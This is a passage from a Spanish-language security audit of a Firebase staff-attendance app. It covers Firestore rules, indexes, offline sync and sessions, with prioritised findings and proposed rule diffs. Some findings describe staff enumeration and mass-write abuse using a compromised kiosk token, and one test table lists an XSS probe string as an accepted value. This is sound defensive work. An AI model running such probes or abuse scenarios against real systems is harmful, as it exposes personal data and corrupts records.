# AUDITORÍA INTEGRAL — Sistema de Control de Asistencia HEPA

**Fecha:** 10 de noviembre de 2026
**Alcance:** código de la aplicación (`js/`), reglas de Firestore y Storage,
`firebase.json`, consultas e índices, PWA, exportaciones, documentación,
respaldo/restauración y operación.
**Modo:** solo diagnóstico. **No se modificó** código de la aplicación ni
`firestore.rules` (congelado). Lo único nuevo son pruebas que demuestran los
problemas y este informe. Nada se ejecutó contra producción: el emulador local
(`demo-hepa`) es el único destino de las pruebas.

> **Estado esperado de la suite normal.** Antes de empezar, `npm test`
> ya tenía **1 prueba fallando** (`tests/entornos.test.js:110`, ver [A-009]) por
> el estado **no confirmado** de `firestore.indexes.json`. No se ha tocado: es
> una decisión tuya (¿se aprueban y se confirman los 4 índices, o se restauran
> los 7?).

---

## 1. Resumen por severidad

| Severidad | Nº | IDs |
|---|--:|---|
| **P0** (bloquea salida en vivo) | 3 | A-002, A-003, A-011 |
| **P1** (alto) | 12 | A-001, A-004, A-005, A-006, A-007, A-012, A-013, A-014, A-015, A-016, A-017, A-018 |
| **P2** (medio) | 14 | A-008, A-009, A-020, A-021, A-022, A-023, A-024, A-025, A-026, A-027, A-028, A-030, A-031, A-040 |
| **P3** (mejora) | 10 | A-019, A-041, A-042, A-043, A-044, A-045, A-046, A-047, A-050, A-051 |

> **Total: 39 hallazgos con ID asignado.** Los identificadores A-010 y
> A-029 quedaron sin uso (reservados al redactar el informe).

**Cómo leer «ESTADO»:** *VERIFICADO* = comprobado en el código (con
`archivo:línea`) o reproducido con una prueba de `tests/auditoria/`.
*SUPUESTO* = no demostrado en este equipo (normalmente requiere la consola de
Firebase o un dispositivo real).

---

## 2. Plan de corrección priorizado

Cada bloque es un commit por área y se hace **solo con tu aprobación**.

| # | Qué | Hallazgos | Esfuerzo |
|---|---|---|---|
| 1 | **Cerrar la escritura masiva del kiosco** (P0): reglas de cuota o Cloud Functions + límite por persona/día. | A-011 | 2–3 d (reglas) / 5 d (Functions) |
| 2 | **Decidir los índices** (P0): confirmar o revertir `firestore.indexes.json`; medir las consultas reales. | A-002 | 0.5 d + espera de construcción |
| 3 | **Alinear la tabla de permisos con las reglas y la app** (P0 de documentación). | A-003 | 2 h |
| 4 | **Reducir la enumeración** (P1): directorio mínimo del kiosco + App Check en modo Aplicar + códigos más largos. | A-001 | 3–5 d + migración |
| 5 | **Sesión y datos en la tablet** (P1): limpieza al cerrar sesión, cierre por inactividad, una sola pestaña. | A-004, A-005, A-017 | 1–2 d |
| 6 | **Estabilidad de la cola offline** (P1): reintento visible, rechazos con verificación y aviso de reloj. | A-006, A-012, A-016 | 2–3 d |
| 7 | **Dependencias y CSP** (P1): jsPDF, SheetJS, DOMPurify transitivo y la CSP documentada. | A-013, A-014 | 2–4 d |
| 8 | **Exportaciones seguras** (P2): neutralizar fórmulas en CSV/Excel/PDF. | A-040 | 4 h |
| 9 | **Código de persona = id** (P1): bloquear el cambio o migrar con copia. | A-007 | 1–2 d |
| 10 | **Validación de contenido en reglas** (P2): nombre, cargo, `dayKey`, `createdAt`, índice. | A-020…A-023 | 1 d |
| 11 | **Documentación** (P1/P2): SEGURIDAD, README, DESPLIEGUE, PRUEBA-TABLET. | A-018, A-019, A-044, A-045 | 1 d |
| 12 | **Operación** (P2/P3): respaldo programado, alertas, pantalla de diagnóstico, E2E. | A-046…A-051 | 3–5 d |


---

## 3. Hallazgos por área

### Área 1 — Reglas de seguridad (`firestore.rules`, `storage.rules`, `firebase.json`)

**Pruebas:** `tests/auditoria/areas1-reglas.test.js` (49 pruebas, todas en
verde) y `tests/auditoria/lib/cobertura.mjs` (informe
`docs/auditoria-cobertura.md`).

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-001 | P1 | Con una cuenta de kiosco comprometida, el personal completo es enumerable (`get` por código + índice del kiosco con todos los códigos). | VERIFICADO |
| A-002 | P0 | `firestore.indexes.json` tiene 4 índices sin confirmar; `firebase.json` lo publicaría (borrando 3 índices). | VERIFICADO |
| A-003 | P0 | La tabla de permisos y la sección de riesgos de `docs/SEGURIDAD.md` no coinciden con las reglas ni con la conducta real. | VERIFICADO |
| A-011 | P0 | Nada limita la cantidad de asistencias que escribe el kiosco. | VERIFICADO |
| A-012 | P1 | Un `permission-denied` se marca «rechazado» y no se puede reintentar desde la interfaz. | VERIFICADO |
| A-016 | P1 | Reloj adelantado/atrasado: el servidor rechaza y la app no avisa. | VERIFICADO (código) |
| A-020 | P2 | Sin validación de contenido: nombre de solo saltos de línea, cargo con `<script>`, `personName` con espacios. | VERIFICADO (prueba) |
| A-021 | P2 | `employees.createdAt` es libre (fecha del cliente, incluso futura). | VERIFICADO (prueba) |
| A-022 | P2 | `dayKey` no se compara con `clientTs`. | VERIFICADO (prueba) |
| A-023 | P2 | `settings/kiosk_index` acepta entradas con campos extra. | VERIFICADO (prueba) |

#### A-001 · Enumeración del personal con la cuenta de kiosco (P1) — VERIFICADO

**Dónde:** `firestore.rules:115` (`allow get: if isStaff() || isKiosk()`),
`firestore.rules:255` (índice del kiosco), `js/config.js:102`
(`pattern: /^[A-Z0-9][A-Z0-9-]{1,19}$/`), `js/repository.js:103`
(`getPersonByCode`), `js/offline/kioskIndex.js` (índice con `code`, nombre
corto y `active` de TODOS).

**Escenario paso a paso**
1. Alguien obtiene la sesión de una tablet (dispositivo sin bloqueo, token
   extraído o contraseña del kiosco que no se rotó al retirar el equipo).
2. Lee `settings/kiosk_index` con un `get`: lista completa de códigos, nombres
   cortos y estado.
3. Para cada código hace `get` de `employees/{code}`: nombre completo, cargo y
   `photoUrl`.
4. Si el índice está desfasado, prueba códigos: el patrón es corto y
   predecible (`HEPA-001`, `HEPA-002`…).

**Impacto:** fuga de datos personales y base para fichar por otros. `list` está
denegado, así que no hay volcado de una vez, pero sí enumeración dirigida.

**Prueba:** `areas1-reglas.test.js` → *A-001 · demuestra fallo conocido: el
kiosco lee la ficha COMPLETA por código*.

**Opciones evaluadas**

| Opción | Ventaja | Costo | Migración |
|---|---|---|---|
| **Códigos largos e impredecibles** (10 caracteres base32) | Corta la fuerza bruta | Cambiar `CODE_RULES`, `isValidCode` y la impresión de credenciales | QRs y códigos nuevos |
| **Directorio mínimo** `kiosk_directory/{code} = {name, active}` y el kiosco lee SOLO esa colección | El kiosco deja de ver cargo, foto e historial | Reglas nuevas + dos escrituras por cambio + cambiar `getPersonByCode` | Convivencia de semanas y script de relleno |
| **App Check en modo Aplicar** | Bloquea clientes no oficiales con token robado | reCAPTCHA v3 + 1–2 semanas en monitor | Bajo |
| **Combinar** directorio + App Check | El kiosco ve lo mínimo y solo desde la app | 3–5 d | Media |

**Recomendación:** App Check en Aplicar (ya preparado,
`js/firebase.js:65-83`) + directorio mínimo. Códigos largos solo si el personal
acepta credenciales nuevas.


#### A-002 · Índices sin confirmar y consultas reales (P0) — VERIFICADO

**Dónde:** `firestore.indexes.json` (4 índices, sin salto de línea final),
`firebase.json:37-40`, `integrity.manifest.json`,
`scripts/integrity-check.mjs:30` (`EXPECTED_INDEXES = 7`),
`docs/DESPLIEGUE.md` §1.3 (dice «siete»).

**Estado actual**
- El archivo de trabajo tiene **4 índices**, todos de `attendance_logs`
  (`dayKey+clientTs`, `personId+clientTs`, `origin+clientTs`,
  `deviceId+clientTs`).
- El commit `5ce3166` tenía **7** (añadía `permisos.fecha`,
  `incapacidades.inicio` y `audit_log.ts`). El archivo **no está confirmado**
  (`git status` → `M firestore.indexes.json`).
- `npm run integrity:check` falla: «tiene 4 índices; se esperan al menos 7» +
  «cambió respecto al hash aprobado».
- `firebase.json` publica ese archivo tal cual: **un `deploy:firestore`
  borraría los 3 índices** que hoy existen en producción.

**Consultas reales de la app** (todas las `getDocs`/`onSnapshot`/`query`):

| # | Consulta | Archivo:línea | Filtro / orden | Índice necesario |
|---|---|---|---|---|
| 1 | `query(employees, orderBy('name'), limit(1000))` | `js/repository.js:89` | orden por `name` | Ninguno (campo único automático) |
| 2 | `onSnapshot(attendance_logs, orderBy('clientTs','desc'), limit(1000))` | `js/repository.js:275` | orden por `clientTs` | Ninguno |
| 3 | `collection(attendance_corrections)` sin orden | `js/repository.js:382` | — | Ninguno |
| 4 | `getDocs(permisos)` y `getDocs(incapacidades)` por persona | `js/repository.js:200-201` y `:214-225` | orden en cliente | Ninguno |
| 5 | `getDoc(employees/{code})` (kiosco) | `js/repository.js:107` | — | Ninguno |
| 6 | `getDocFromServer(attendance_logs/{id})` | `js/repository.js:326` | — | Ninguno |
| 7 | `getDoc(settings/kiosk_index)` | `js/repository.js:396` | — | Ninguno |

**Conclusión:** **ninguna consulta de la aplicación exige índice compuesto
hoy**. Los 4 índices de `attendance_logs` son previsión; los 3 históricos
tampoco los usa ninguna consulta. El panel filtra en memoria (A-025).

**Riesgo real:** el P0 no es «falta un índice para una consulta» sino que el
archivo publicado **borra índices sin decisión explícita** y que la
comparación automática («se esperan 7») ya no representa la realidad.

**Solución propuesta (sin aplicar)**
1. Decidir el conjunto definitivo. Si el panel sigue filtrando en memoria,
   `{ "indexes": [], "fieldOverrides": [] }` es suficiente y honesto.
2. Alinear `EXPECTED_INDEXES` y regenerar `integrity.manifest.json`
   (`npm run integrity:update`).
3. Corregir `docs/DESPLIEGUE.md` §1.3.

#### A-003 · La tabla de permisos y los riesgos no coinciden con las reglas (P0 documentación) — VERIFICADO

**Dónde:** `docs/SEGURIDAD.md:44-67` (tabla) y `:177-193` (riesgos
residuales), frente a `firestore.rules` y al cliente.

| Filas / afirmación | La documentación dice | Lo real |
|---|---|---|
| `attendance_corrections` — update/delete | ❌ | `firestore.rules:220` `if false`. **Correcto.** Pero la justificación (§2 decisión 2: «un segundo intento falla porque `setDoc` sobre un id ocupado requiere `update`») es inexacta: `setDoc` es un *upsert*; falla porque no se permite `update`. |
| `employees/*/permisos` — read supervisor ✅ / `incapacidades` ❌ | correcto | `firestore.rules:131` / `:145`. **La app viola el modelo**: `js/main.js:134-153` suscribe permisos de todas las personas para supervisor y `js/main.js:209-213` solo oculta la pestaña (las suscripciones siguen vivas, A-024). |
| `audit_log` — read solo admin | correcto | `firestore.rules:226`. Sin hallazgo en reglas. |
| §6 riesgo «fichar por otra persona» — *mitigación*: «anti-duplicado de 60 s, bloqueo tras 5 intentos» | sugiere límite del servidor | Esos controles viven SOLO en el cliente (`js/offline/counters.js`, `js/asistencia.js`); las reglas no aplican ninguno (A-011). |
| §3 «si el reloj … la app debe informarlo con un mensaje claro» | requisito | No existe esa comprobación (A-016). |

**Solución propuesta (documentación):** reescribir §2 como «las reglas» con una
columna «consulta que hace la app»; en §6 cambiar «mitigado por» por «detectable
con». **Esfuerzo:** 2 h.

#### A-011 · Sin límite de escritura para el kiosco (P0) — VERIFICADO

**Dónde:** `firestore.rules:164-197` (solo valida tipos y formatos).
**Prueba:** *A-011 · demuestra fallo conocido: 10 registros idénticos seguidos
son aceptados*.

**Escenario:** cuenta de kiosco comprometida (o un script con el token) crea
10 000 documentos válidos de `attendance_logs` en un minuto, con `clientTs` de
hoy y `personId` de personas reales. Cada escritura cuesta en Blaze y ensucia
los reportes; el anti-duplicado de la app no interviene porque no se usa la app.

**Impacto:** coste económico, datos falsos y ningún aviso automático (A-050).

**Solución propuesta (no aplicada).** Las reglas no pueden contar documentos:

*(a) Documento «slot» por persona, acción y día (id determinista)*

```diff
+    match /attendance_slots/{slotId} {
+      allow read: if isStaff();
+      allow create: if (isKiosk() || isAdmin())
+        && slotId.matches('^[A-Z0-9-]{2,20}_(ENTRADA|COMIDA_SALIDA|COMIDA_REGRESO|SALIDA)_[0-9]{4}-[0-9]{2}-[0-9]{2}$')
+        && request.resource.data.keys().hasOnly(['personId', 'action', 'dayKey', 'logId'])
+        && request.resource.data.personId + '_' + request.resource.data.action + '_' + request.resource.data.dayKey == slotId;
+      allow update, delete: if false;
+    }
@@
     match /attendance_logs/{logId} {
       allow create: if (isKiosk() || isAdmin())
+        && exists(/databases/$(database)/documents/attendance_slots/$(request.resource.data.personId + '_' + request.resource.data.action + '_' + request.resource.data.dayKey))
```

`js/repository.js` `createLog()` escribiría el slot y el log en **una
transacción** (si el slot ya existe, la entrada duplicada del día se rechaza en
el servidor).

*Pruebas a añadir:* «la segunda ENTRADA del día de la misma persona es
rechazada», «dos personas a la misma hora se aceptan», «el kiosco no puede
borrar el slot», «sin red el slot también queda en la caché (sigue siendo
idempotente)».

*(b) Cloud Functions + App Check en Aplicar:* una Function `onDocumentCreated`
valida la ráfaga por `deviceId`. Requiere plan Blaze y Functions (hoy no hay).

**Esfuerzo:** (a) 2–3 d con migración del día en curso; (b) 5 d.


**Esfuerzo:** 0.5 d de decisión + 10–60 min de construcción si se despliegan.


#### A-012 · Rechazo marcado sin verificación y sin reintento (P1) — VERIFICADO

**Dónde:** `js/asistencia.js:267-269` (`markRejected` en el `catch` de la
promesa de `setDoc`), `js/offline/sync.js:59-84` (si el documento **no existe**
en el servidor lo marca `not-confirmed` y **no** lo reenvía),
`js/repository.js:338-353` (`retryLog` existe pero **ninguna vista lo llama**).

**Escenario:** la tablet escribe sin red; el token del kiosco se revoca antes de
sincronizar. Al volver la red Firestore reintenta, el servidor responde
`permission-denied`, la app marca **rechazado** y no hay botón para reenviar.

**Impacto:** pérdida operativa silenciosa: el cheque existe en la tablet (como
«rechazado») y no en la base; el administrador debe recuperarlo del CSV y
capturarlo a mano.

**Solución propuesta:** botón «Reintentar» en `renderQueue()`
(`js/views/admin.js:152-192`) que llame a `retryLog()` tras
`logExistsOnServer()`; incluir `logId` en `rejectedToCsv()`. **Esfuerzo:** 1 d.

#### A-016 · Reloj del dispositivo sin aviso (P1) — VERIFICADO (código)

**Dónde:** `firestore.rules:188-189` (de −30 días a +5 min),
`js/asistencia.js:206-277` (no compara relojes), `docs/SEGURIDAD.md:115-117`
(lo exige).

**Escenario:** tablet con la fecha en 2019 o adelantada 2 h. Cada check se
confirma («Registrado») porque entra en la caché; minutos después el servidor lo
rechaza y aparece como rechazado sin explicar el motivo. Con más de 30 días de
desfase **todos** se rechazan.

**Pruebas del límite:** `areas1-reglas.test.js` → *rechaza clientTs en el futuro
lejano* y *clientTs de hace más de 30 días*.

**Solución propuesta:** comparar `clientTs` con la hora del servidor (por
ejemplo `settings/server_time` de solo lectura) y bloquear el registro con un
aviso «Revisa la fecha y hora de la tablet». **Esfuerzo:** 1 d.

#### A-020 a A-023 · Validación de contenido en reglas (P2) — VERIFICADO (pruebas)

| ID | Regla | Hoy acepta | Prueba |
|---|---|---|---|
| A-020 | `employees.name` (`:122-123`), `role` (`:124`), `attendance_logs.personName` (`:179-180`) | `"\n\n"`, `"  "`, `<script>alert(1)</script>` | *acepta un name de solo saltos de línea*, *personName de solo espacios*, *acepta un rol con caracteres de control* |
| A-021 | `employees.createdAt` (`:119`) | cualquier fecha, incluso 2099 | *acepta un createdAt manipulable por el cliente* |
| A-022 | `attendance_logs.dayKey` (`:190`) | `2020-01-01` con `clientTs` de hoy | *dayKey NO se compara con clientTs* |
| A-023 | `settings/kiosk_index.people` (`:260-261`) | `{code,name,active,sueldo:1000}` | *el índice acepta entradas con campos extra* |

**Solución propuesta (diff, sin aplicar).** Ojo: el patrón de nombres exige
decidir el alfabeto (acentos, apóstrofe, guion).

```diff
@@ employees (create, update)
-        && isText(request.resource.data.name, 80)
-        && request.resource.data.name.size() >= 2
+        && request.resource.data.name is string
+        && request.resource.data.name.size() >= 2
+        && request.resource.data.name.size() <= 80
+        && request.resource.data.name.matches('^[A-Za-zÁÉÍÓÚÜÑáéíóúüñ0-9 .,\\'-]+$')
@@ employees
-        && isText(request.resource.data.role, 60)
+        && request.resource.data.role is string
+        && request.resource.data.role.matches('^[A-Za-zÁÉÍÓÚÜÑáéíóúüñ0-9 .,\\'/-]{0,60}$')
+        && (!('createdAt' in request.resource.data) || request.resource.data.createdAt == request.time)
@@ settings/kiosk_index
+        && request.resource.data.people.all(p,
+             p.keys().hasOnly(['code', 'name', 'active']) && p.keys().hasAll(['code', 'name', 'active']))
```

Para A-022 no hay conversión de zona horaria en reglas: la alternativa es
**no confiar en `dayKey`** y calcularlo en el reporte desde `clientTs` (cambio
de app).

#### Resto del área 1 — qué se comprobó y resultado

- **`storage.rules`:** todo denegado (`storage.rules:11-15`); la app no usa
  Storage (sin `getStorage`/`storage()` en `js/`). **Sin hallazgos.**
- **Cabeceras de `firebase.json`:** CSP, HSTS, nosniff, Referrer-Policy,
  Permissions-Policy (`camera=(self)`), X-Frame-Options, COOP y CORP presentes
  (`firebase.json:6-22`); `Cache-Control` correcto. **Sin hallazgos** (la CSP
  frente a dependencias externas se trata en A-014).
- **`rewrites`:** `** → /index.html` (SPA sin rutas). **Sin hallazgos.**
- **`ignore` y `dist/`:** 30 archivos, 2.6 MB, sin `.env`, respaldos, capturas
  ni pruebas. **Sin hallazgos.**
- **Tipos erróneos, ids raros, números negativos, listas enormes, roles en
  mayúsculas, claims ausentes:** cubiertos por pruebas; **rechazados** salvo lo
  listado arriba.
- **Proveedor anónimo:** las reglas no miran `sign_in_provider`; un usuario
  anónimo **con claim `role`** sería tratado como ese rol. Hoy los claims solo
  se ponen con el Admin SDK (`scripts/set-claims.mjs`): riesgo **teórico**. Se
  cierra desactivando el proveedor anónimo (A-019, P3).
- **Ramas de reglas sin cobertura:** las 4 denegaciones explícitas; cerradas
  con `A-012 · ramas de denegación explícita`. Detalle en
  `docs/auditoria-cobertura.md`.


---

### Área 2 — Consultas, índices y cuotas

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-002 | P0 | (índices) Ver área 1. | VERIFICADO |
| A-024 | P2 | Suscripciones de permisos: el supervisor abre una por persona y la pestaña se oculta sin cancelarlas. | VERIFICADO |
| A-025 | P2 | Los listeners no tienen filtro de fecha ni paginación: 1000 registros por regla de Firestore. | VERIFICADO |
| A-026 | P2 | Cada escritura del kiosco cuesta 1 lectura extra por `exists()`; cada cambio de persona cuesta 1 lectura del índice + escritura de hasta 5000 entradas. | VERIFICADO (código) |
| A-027 | P2 | Con datos reales se agota la cuota gratuita; la app no distingue `resource-exhausted` en los mensajes. | SUPUESTO (cuota) / VERIFICADO (mensajes) |

#### A-024 · Suscripciones de permisos sin cancelar para supervisor (P2) — VERIFICADO

**Dónde:** `js/main.js:134-153` (`refreshPermitsSubscriptions`: una suscripción
a `permisos` **por persona**), `:209-213` (`applyRoleToUi` solo oculta
`#tab-records`), `:171` (`renderLogs`).

**Escenario:** supervisor abre el panel con 100 personas → 100 listeners
`onSnapshot` abiertos aunque su pestaña de registros esté oculta. Cada cambio en
cualquier permiso re-renderiza toda la lista de asistencias.

**Impacto:** lecturas innecesarias (cada listener descarga la subcolección al
abrir) y memoria. **Solución:** suscribir permisos solo al abrir la pestaña
«Registros» y solo con rol admin; cancelar al cerrarla. **Esfuerzo:** 0,5 d.

#### A-025 · Listeners sin rango de fechas ni paginación (P2) — VERIFICADO

**Dónde:** `js/repository.js:89` (`limit(1000)` personas) y `:275`
(`limit(1000)` registros por `clientTs`).

**Escenario:** con 100 personas × 4 cheques × 250 días = 100 000 registros, el
panel solo ve los 1000 más recientes y los filtros de fecha se aplican **en
memoria** (`js/views/admin.js:84-94`) sobre esos 1000: un reporte de enero deja
de ser correcto en cuanto se superan los 1000 registros desde entonces.

**Impacto:** reportes incompletos sin aviso. **Solución:** filtrar en la
consulta por `dayKey`/`clientTs` (y entonces sí harán falta índices, A-002) o
paginar con `startAfter`. **Esfuerzo:** 2 d.

#### A-026 · Coste de reglas y del índice (P2) — VERIFICADO (código)

Medido por lectura del código, no en producción:

| Operación | Lecturas extra | Escrituras | Nota |
|---|---|---|---|
| Alta de persona (`createPerson`) | 1 (`readKioskIndex`) | 2 (`employees` + índice completo) | El índice reescribe **todas** las entradas |
| Edición / activar-desactivar (`updatePerson`) | 1 | 2 | Ídem |
| Baja (`deletePerson`) | 1 + 2 (`getDocs` de permisos e incapacidades) | 1 + N + 1 (índice) | Un solo lote |
| Check del kiosco (`createLog`) | **1 por `exists()`** (`firestore.rules:178`) | 1 | Lectura local si la caché está caliente |
| Corrección (`cancelLog`) | 1 (`exists()` en la regla) | 1 | |

Con A-011 (a) se añadiría **1 lectura más por check**. **Solución:** mantener el
índice por documento (`kiosk_directory/{code}`) en lugar de reescribir la lista
de 5000. **Esfuerzo:** incluido en A-001.

#### A-027 · Cuotas (P2) — SUPUESTO (cifras) / VERIFICADO (mensajes)

**Estimación** (4 checks por persona y día, 22 días laborables, panel abierto 20
veces al día). Se **supone** una cuota Spark de 50 000 lecturas y 20 000
escrituras diarias: hay que confirmarla en la consola (no se comprobó en
producción).

| N personas | Escrituras/día (checks) | Lecturas por check | Lecturas del panel/día (20 × 1000) | Total lecturas/día | ¿Cabe en Spark? |
|--:|--:|--:|--:|--:|---|
| 20 | 80 | 80 | 20 000 | ≈ 20 100 | Sí (≈40 %) |
| 50 | 200 | 200 | 20 000 | ≈ 20 500 | Sí (≈41 %) |
| 100 | 400 | 400 | 20 000 | ≈ 20 900 | Sí (≈42 %) |

Con más actividad (panel más veces, permisos por persona, primer arranque del
kiosco) se llega al límite. En **Blaze** el coste es de céntimos al día para este
volumen, pero desaparece el techo. Almacenamiento: ~0,5 KB por registro → 100
personas × 4 × 250 días ≈ 50 MB/año.

**Qué pasa al agotar la cuota:** `resource-exhausted`. La app confirma al
usuario **antes** de conocer el resultado; el error se anota como `errorCode`
en el registro local y se ve en el panel, pero el mensaje del kiosco fue
«Registrado». **No se pierde el registro** (caché + CSV de rechazados), pero el
personal cree que fichó. **Solución:** tratar `resource-exhausted` con un aviso
explícito. **Esfuerzo:** 0,5 d.
---

### Área 3 — Registro de asistencia, cola offline y sincronización

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-005 | P1 | Dos pestañas en la tablet: no se detecta; comparten `localStorage` e IndexedDB. | VERIFICADO (código) |
| A-006 | P1 | Dos administradores editando personas: el índice (`settings/kiosk_index`) se pierde («última escritura gana») y no hay «Reconstruir índice». | VERIFICADO (código) |
| A-007 | P1 | Cambiar el código de una persona crea un duplicado lógico y no migra subcolecciones. | VERIFICADO (código) |
| A-012 | P1 | Rechazos sin verificación y sin reintento (área 1). | VERIFICADO |
| A-015 | P2 | Sin manejador global de errores (`unhandledrejection`/`error`). | VERIFICADO |
| A-016 | P1 | Reloj sin aviso (área 1). | VERIFICADO |
| A-017 | P2 | El temporizador de inactividad se reinicia con cualquier toque; en segundo plano se congela. | VERIFICADO (código) |
| A-028 | P2 | Borrar una persona no garantiza el borrado completo (subcolecciones >500, documentos «fantasma» de la app antigua). | SUPUESTO |

Pruebas: `tests/auditoria/areas1-reglas.test.js` (A-011, límites del reloj),
`tests/auditoria/areas7-intermitencia.test.js` y las suites existentes
`tests/offline.test.js` y `tests/asistencia.test.js`, que se ejecutan dentro de
`npm run audit:rules` (60 pruebas en verde).

#### A-005 · Dos pestañas en el kiosco (P1) — VERIFICADO (código)

**Dónde:** `js/firebase.js:120-130` (`persistentMultipleTabManager`),
`js/offline/counters.js` (anti-duplicado en `localStorage`), `js/views/kiosco.js`
(estado de la vista en memoria).

**Escenario:** la tablet abre la app dos veces. Las pestañas comparten IndexedDB
y `localStorage`, así que el anti-duplicado de 60 s **viaja entre ellas**, pero
cada una mantiene su propia persona/código en pantalla y ambas piden la cámara
(la segunda recibe `NotReadableError`). Un check en la pestaña A deja a la B con
el contador de intentos fallidos actualizado sin que el usuario lo sepa.

**Impacto:** confusión y dos registros casi simultáneos desde dos pestañas.
**Solución:** `BroadcastChannel` o Web Locks para que solo una pestaña esté
activa. **Esfuerzo:** 1 d.

#### A-006 · Índice del kiosco: concurrencia y reconstrucción (P1) — VERIFICADO (código)

**Dónde:** `js/repository.js:143-210` (cada alta/edición/baja lee el índice y
reescribe **el documento completo** en un `writeBatch`), `firestore.rules:257-262`
(un solo documento).

**Escenario A (dos administradores):** admin 1 crea `HEPA-200` y admin 2 crea
`HEPA-201` en el mismo segundo. Ambos leen el índice antiguo y escriben su
lista: **el último pisa al primero** y el kiosco se queda sin una de las dos
personas hasta la siguiente edición. La app no muestra ningún error.

**Escenario B (índice desfasado):** una escritura fallida tras el alta, o una
restauración parcial, deja el índice incompleto. **No existe forma de
reconstruirlo** desde `employees`.

**Solución propuesta:** (1) transacción que relea y compare, o el directorio por
documento de A-001; (2) botón «Reconstruir índice» (solo admin) en la pestaña
Personas que lea todas las personas y escriba el índice en lotes.
**Esfuerzo:** 2 d.

#### A-007 · Cambiar el código de una persona (P1) — VERIFICADO (código)

**Dónde:** `js/views/personas.js:163-183` (`savePerson` → `updatePerson`),
`js/repository.js:169-189` (`updatePerson(code)` escribe `employees/{code}` y
guarda `code: normalized` dentro), `js/paths.js:6` («el id del documento ES el
código»).

**Escenario:** el admin cambia el código de `HEPA-101` a `HEPA-555`. Se guarda
la ficha **en el documento viejo** con `code: 'HEPA-555'`; `employees/HEPA-555`
**no existe**. El QR y el kiosco buscan `HEPA-555`, no lo encuentran y **la
persona no puede fichar**; `HEPA-101` conserva permisos e incapacidades con un
código que ya no corresponde.

**Evidencia de la regla:** `areas1-reglas.test.js` → *rechaza un id de documento
que no cumple el patrón de código* (en creación `code == id`; en `update` de un
id existente el valor puede diferir).

**Solución propuesta:** (a) bloquear el campo código al editar o (b) migrar
(crear nuevo documento, copiar subcolecciones, actualizar índice, borrar el
antiguo y auditarlo). **Esfuerzo:** (a) 2 h, (b) 1–2 d.

#### A-015 · Sin manejador global de errores (P2) — VERIFICADO

**Búsqueda:** `window.onerror` y `unhandledrejection` en `js/`: **0
resultados**. Hay `catch` vacíos deliberados (`js/utils/audit.js:25-28`,
`js/firebase.js:191-193`, `js/pwa/camera.js:233-235`), pero no hay último
recurso. **Solución:** manejador global que muestre `MESSAGES.genericError` y
registre el error sin datos personales. **Esfuerzo:** 0,5 d.

#### A-017 · Inactividad y segundo plano (P2) — VERIFICADO (código)

**Dónde:** `js/views/kiosco.js:722-724` (`pointerdown` reinicia el contador),
`js/config.js:118` (`idleResetSeconds: 15`).

**Escenario:** toques accidentales en una tablet de pared mantienen el código y
las iniciales en pantalla; con la pestaña en segundo plano los timers se
congelan y al volver no se reprograman hasta que hay interacción.

**Solución propuesta:** reiniciar el contador solo con interacción en el teclado
y llamar a `resetKiosco()` al pasar a `visibilityState === 'hidden'`.
**Esfuerzo:** 4 h.

#### A-028 · Borrado de persona y cascada (P2) — SUPUESTO

**Dónde:** `js/repository.js:195-210` (`deletePerson` borra lo que devuelve
`getDocs` en **un solo** `writeBatch`).
**No verificado:** el comportamiento con más de 500 documentos en una
subcolección (límite de `writeBatch`) ni con documentos «fantasma» de la app
antigua (`artifacts/...`). **Solución:** `recursiveDelete()` del Admin SDK o
lotes de 400 + borrado de `artifacts`. **Esfuerzo:** 0,5 d.


---

### Área 4 — Autenticación, sesiones y las dos apps de Firebase

| ID | Sev. | Hallazgo | Estado |
|---|---|---|---|
| A-004 | P1 | Cerrar sesión de admin en la tablet **borra el índice del kiosco** y no cierra la sesión por inactividad. | VERIFICADO (código) |
| A-008 | P2 | «Desvincular dispositivo» no borra la cola, los contadores ni el índice local. | VERIFICADO (código) |
| A-019 | P3 | Mensajes de Auth correctos frente a enumeración, pero sin límite de intentos del cliente en login/desvincular. | VERIFICADO (código) |

#### A-004 · Cierre de sesión de admin en una tablet compartida (P1) — VERIFICADO (código)

**Dónde:** `js/main.js:294-304` (acción `logout`):

```js
permitsUnsubscribers.forEach((unsubscribe) => unsubscribe());
clearSubscriptions();
clearLocalIndex();          // ← borra el índice del KIOSCO
stopSyncLoop();             // ← detiene la sincronización del KIOSCO
await authApi.logoutAdmin();
showView(VIEWS.KIOSCO);
```

**Qué ocurre**
1. `clearLocalIndex()` elimina `hepa.kioskIndex`: el **kiosco** pierde la
   validación sin conexión hasta que vuelva a haber red (`js/main.js:522-533`).
   Tablet sin red tras entrar y salir del panel → el personal **no puede
   fichar** (`MESSAGES.offlineUnknownCode`).
2. `stopSyncLoop()` deja de programar la reconciliación de la cola del kiosco
   hasta recargar la app.
3. El panel sigue en el DOM: `showView()` oculta `#view-admin` pero **no
   vacía** `#logs-container`, `#people-container`, `#queue-list` ni los filtros.
   No hay rutas (no hay «Atrás» que muestre el panel), pero los nodos con
   nombres y cargos quedan en memoria.
4. **No hay cierre por inactividad**: la sesión de admin
   (`browserSessionPersistence`) dura hasta cerrar la pestaña.

**Solución propuesta:** que `clearLocalIndex()`/`stopSyncLoop()` vivan solo en
la desvinculación; vaciar los contenedores al salir; cierre automático a los
15 min. **Esfuerzo:** 1 d.

#### A-008 · «Desvincular dispositivo» (P2) — VERIFICADO (código)

**Dónde:** `js/views/login.js:100-104`, `js/auth.js:167-173`.

**Escenario:** se desvincula una tablet que cambia de sucursal o se pierde.
Quedan en el dispositivo: la caché de Firestore (IndexedDB), `hepa.pendingLogs`,
`hepa.counters`, `hepa.cameraId` y `hepa.kioskIndex` (nombres cortos de todo el
personal). El índice **sigue legible** tras desvincular.

**Solución propuesta:** borrar `hepa.*`, `firebaseLocalStorageDb` y las bases de
caché de Firestore, con confirmación. **Esfuerzo:** 0,5 d.

#### A-019 · Mensajes de Auth y límite de intentos (P3) — VERIFICADO (código)

`js/auth.js:24-49`: `user-not-found`, `wrong-password` e `invalid-credential`
comparten mensaje («Correo o contraseña incorrectos»): **no revela si el correo
existe**. `user-disabled` sí lo revela («Este usuario está deshabilitado»): es
una decisión de producto.

**Falta:** `js/views/login.js:39-90` no limita intentos en el cliente (solo
actúa el límite de Firebase). El kiosco sí tiene bloqueo
(`js/offline/counters.js`). **Solución:** retroceso progresivo local.
**Esfuerzo:** 4 h.

**App Check:** `js/firebase.js:65-83` — sin clave no se inicializa y la app
